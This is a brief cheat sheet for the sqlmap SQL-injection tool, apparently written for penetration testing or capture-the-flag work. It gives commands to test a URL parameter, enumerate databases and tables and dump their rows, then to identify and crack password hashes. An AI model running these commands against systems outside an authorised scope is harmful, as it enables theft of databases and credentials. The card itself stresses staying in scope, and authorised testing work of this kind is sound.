# sqlmap

**What it does:** Automatically tests a web parameter for SQL injection and can extract database content.

**Use it when:** you have found an in-scope URL or form parameter that looks injectable (database errors, odd behaviour with a quote).

**Skip it when:** you have not confirmed a parameter exists, or manual testing is quicker. It is noisy and many requests.

**Commands:**
- `sqlmap -u 'URL?id=1' --batch` (test the `id` parameter)
- `sqlmap -u 'URL?id=1' --batch --dbs` (list databases)
- `sqlmap -u 'URL?id=1' --batch -D DB --tables`
- `sqlmap -u 'URL?id=1' --batch -D DB -T TABLE --dump`
- `sqlmap -r request.txt --batch` (use a saved request)

**Reading the output:** `parameter 'id' is vulnerable` plus the injection type (boolean, error, time, union) means it works. The dump shows rows; look for users, hashes and flags.

**Pitfalls:** Always use `--batch` so it never waits for input. Start with the lowest risk and level; raising `--level` and `--risk` adds many more and more dangerous requests. Time-based tests are slow. Only test targets in scope.

**Next:** Password hashes: `hashid`, then `john`. A flag in a table: report it. Not injectable: check other parameters by hand.
